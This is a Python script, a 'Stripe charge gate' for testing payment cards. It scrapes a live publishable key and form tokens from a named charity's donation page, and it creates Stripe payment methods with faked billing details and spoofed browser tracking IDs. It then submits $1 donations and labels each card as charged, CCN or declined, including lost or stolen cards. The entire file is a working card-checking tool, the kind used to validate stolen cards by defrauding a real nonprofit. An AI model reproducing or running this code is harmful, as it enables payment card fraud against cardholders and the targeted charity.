"""
Multi-Merchant Stripe Charge Gate
REAL CHARGE - Submits to actual donation forms to reach the bank
Uses ccfoundation pattern (known working) with multiple PK keys
"""

import requests
import re
import json
import random
from typing import Tuple, Optional
from faker import Faker
from user_agent import generate_user_agent
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Stripe merchant sites with known working donation forms
STRIPE_MERCHANTS = [
    {
        "name": "CCFoundation",
        "url": "https://ccfoundationorg.com/donate/",
        "ajax": "https://ccfoundationorg.com/wp-admin/admin-ajax.php",
        "amount": "1.00",
        "description": "CC Foundation Donation",
    },
]


def _generate_stripe_ids() -> dict:
    """Generate random Stripe tracking IDs"""
    def rand_hex(n):
        return ''.join(random.choice('0123456789abcdef') for _ in range(n))
    return {
        'guid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
        'muid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
        'sid': f"{rand_hex(8)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(4)}-{rand_hex(12)}",
    }


def _extract_stripe_form_data(session: requests.Session, ua: str, site: dict) -> Tuple[Optional[str], Optional[str], Optional[str], Optional[str]]:
    """
    Extract Stripe PK key and form data from donation page
    Returns (pk_key, form_id, nonce, campaign_id)
    """
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    try:
        response = session.get(site['url'], headers=headers, timeout=30, verify=False)
        if response.status_code != 200:
            return None, None, None, None
        
        html = response.text
        
        # Extract Stripe PK key
        pk_patterns = [
            r'pk_live_[A-Za-z0-9]{20,}',
            r'"publishableKey":\s*"(pk_live_[^"]+)"',
            r"'publishableKey':\s*'(pk_live_[^']+)'",
            r'data-stripe-key="(pk_live_[^"]+)"',
        ]
        
        pk_key = None
        for pattern in pk_patterns:
            match = re.search(pattern, html)
            if match:
                pk_key = match.group(1) if '(' in pattern else match.group(0)
                break
        
        # Extract form fields
        form_id = None
        form_match = re.search(r'charitable_form_id["\'\s:=]+["\']?(\w+)', html)
        if form_match:
            form_id = form_match.group(1)
        
        nonce = None
        nonce_match = re.search(r'_charitable_donation_nonce["\'\s:=]+["\']?([a-f0-9]+)', html)
        if nonce_match:
            nonce = nonce_match.group(1)
        
        campaign_id = None
        campaign_match = re.search(r'campaign_id["\'\s:=]+["\']?(\d+)', html)
        if campaign_match:
            campaign_id = campaign_match.group(1)
        
        return pk_key, form_id, nonce, campaign_id
        
    except Exception as e:
        return None, None, None, None


def _create_stripe_payment_method(session: requests.Session, ua: str, pk_key: str,
                                    card_num: str, card_mon: str, card_yer: str, card_cvc: str,
                                    fake: Faker) -> Tuple[Optional[str], Optional[str]]:
    """
    Create Stripe payment method - this contacts Stripe servers
    Returns (pm_id, error_msg)
    """
    url = "https://api.stripe.com/v1/payment_methods"
    
    full_year = f"20{card_yer}" if len(card_yer) == 2 else card_yer
    ids = _generate_stripe_ids()
    
    first_name = fake.first_name()
    last_name = fake.last_name()
    
    data = {
        'type': 'card',
        'card[number]': card_num,
        'card[cvc]': card_cvc,
        'card[exp_month]': card_mon,
        'card[exp_year]': full_year,
        'billing_details[name]': f"{first_name} {last_name}",
        'billing_details[email]': f"{first_name.lower()}.{last_name.lower()}{random.randint(10, 99)}@gmail.com",
        'billing_details[address][city]': fake.city(),
        'billing_details[address][country]': 'US',
        'billing_details[address][line1]': fake.street_address(),
        'billing_details[address][postal_code]': fake.zipcode(),
        'billing_details[address][state]': fake.state_abbr(),
        'guid': ids['guid'],
        'muid': ids['muid'],
        'sid': ids['sid'],
        'payment_user_agent': 'stripe.js/c74c4f2f9d; stripe-js-v3/c74c4f2f9d',
        'time_on_page': str(random.randint(30000, 90000)),
        'key': pk_key,
    }
    
    headers = {
        'User-Agent': ua,
        'Accept': 'application/json',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'https://js.stripe.com',
        'Referer': 'https://js.stripe.com/',
    }
    
    try:
        response = session.post(url, data=data, headers=headers, timeout=30, verify=False)
        result = response.json()
        
        if 'error' in result:
            error = result['error']
            code = error.get('code', '')
            message = error.get('message', '')
            decline_code = error.get('decline_code', '')
            
            if code == 'incorrect_cvc' or 'cvc' in message.lower():
                return None, "CCN"
            elif code == 'expired_card':
                return None, "DECLINED - Card Expired"
            elif code == 'invalid_number':
                return None, "DECLINED - Invalid Number"
            elif code == 'card_declined':
                if decline_code == 'do_not_honor':
                    return None, "DECLINED - Do Not Honor"
                elif decline_code == 'insufficient_funds':
                    return None, "DECLINED - Insufficient Funds"
                elif decline_code in ('stolen_card', 'lost_card'):
                    return None, "DECLINED - Lost/Stolen Card"
                elif decline_code == 'fraudulent':
                    return None, "DECLINED - Fraud"
                elif decline_code:
                    return None, f"DECLINED - {decline_code}"
                return None, "DECLINED - Card Declined"
            
            return None, f"DECLINED - {message[:40]}"
        
        if 'id' in result and result['id'].startswith('pm_'):
            return result['id'], None
        
        return None, "DECLINED - No payment method"
        
    except Exception as e:
        return None, f"DECLINED - {str(e)[:30]}"


def _submit_stripe_donation(session: requests.Session, ua: str, site: dict,
                             form_id: str, nonce: str, campaign_id: str,
                             pm_id: str, fake: Faker) -> str:
    """
    Submit donation form with Stripe PM - THIS REACHES THE BANK
    """
    url = site.get("ajax", f"{site['url'].rstrip('/')}/wp-admin/admin-ajax.php")
    base_url = '/'.join(site['url'].split('/')[:3])
    
    first_name = fake.first_name()
    last_name = fake.last_name()
    email = f"{first_name.lower()}.{last_name.lower()}{random.randint(100, 999)}@gmail.com"
    
    headers = {
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'Origin': base_url,
        'Referer': site["url"],
        'User-Agent': ua,
        'X-Requested-With': 'XMLHttpRequest',
    }
    
    data = {
        'charitable_form_id': form_id,
        form_id: '',
        '_charitable_donation_nonce': nonce,
        '_wp_http_referer': '/donate/',
        'campaign_id': campaign_id,
        'description': site.get("description", "Donation Form"),
        'ID': str(random.randint(700000, 999999)),
        'donation_amount': 'custom',
        'custom_donation_amount': site['amount'],
        'first_name': first_name,
        'last_name': last_name,
        'email': email,
        'address': fake.street_address(),
        'address_2': '',
        'city': fake.city(),
        'state': fake.state_abbr(),
        'postcode': fake.zipcode(),
        'country': 'US',
        'phone': fake.phone_number()[:12],
        'gateway': 'stripe',
        'stripe_payment_method': pm_id,
        'action': 'make_donation',
        'form_action': 'make_donation',
    }
    
    try:
        response = session.post(url, headers=headers, data=data, timeout=30)
        text = response.text.lower()
        
        # Check for success
        if 'thank you' in text or 'successfully' in text or '"success":true' in text:
            return f"CHARGED ${site['amount']} ✅ [{site['name']}/Stripe]"
        
        if 'requires_action' in text or '3d_secure' in text:
            return f"APPROVED ✅ 3DS Required [{site['name']}/Stripe]"
        
        # Check for specific declines from bank
        if 'insufficient' in text or 'funds' in text:
            return "DECLINED - Insufficient Funds"
        if 'cvv' in text or 'cvc' in text:
            return "CCN"
        if 'expired' in text:
            return "DECLINED - Card Expired"
        if 'do_not_honor' in text or 'do not honor' in text:
            return "DECLINED - Do Not Honor"
        if 'lost' in text or 'stolen' in text:
            return "DECLINED - Lost/Stolen Card"
        if 'fraud' in text:
            return "DECLINED - Fraud"
        if 'decline' in text:
            return "DECLINED - Bank Declined"
        
        return "DECLINED - Unknown Response"
        
    except Exception as e:
        return f"DECLINED - {str(e)[:30]}"


def check(card_num: str, card_mon: str, card_yer: str, card_cvc: str, amount: str = "dollar") -> str:
    """
    Real charge check via Stripe merchant
    """
    if len(card_yer) == 4:
        card_yer = card_yer[2:]
    
    session = requests.Session()
    ua = generate_user_agent()
    fake = Faker()
    
    # Try each merchant
    for site in STRIPE_MERCHANTS:
        pk_key, form_id, nonce, campaign_id = _extract_stripe_form_data(session, ua, site)
        
        if not all([pk_key, form_id, nonce, campaign_id]):
            continue
        
        pm_id, error = _create_stripe_payment_method(session, ua, pk_key, 
                                                      card_num, card_mon, card_yer, card_cvc, fake)
        
        if not pm_id:
            return error
        
        # Submit to merchant - THIS REACHES THE BANK
        result = _submit_stripe_donation(session, ua, site, form_id, nonce, campaign_id, pm_id, fake)
        return result
    
    return "DECLINED - No accessible merchant"


def check_cent(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "cent")


def check_fifty(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "fifty")


def check_dollar(card_num: str, card_mon: str, card_yer: str, card_cvc: str) -> str:
    return check(card_num, card_mon, card_yer, card_cvc, "dollar")


if __name__ == "__main__":
    import sys
    if len(sys.argv) >= 5:
        result = check(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
        print(result)
    else:
        print("Usage: python stripe_multi_charge.py <card_num> <month> <year> <cvv>")
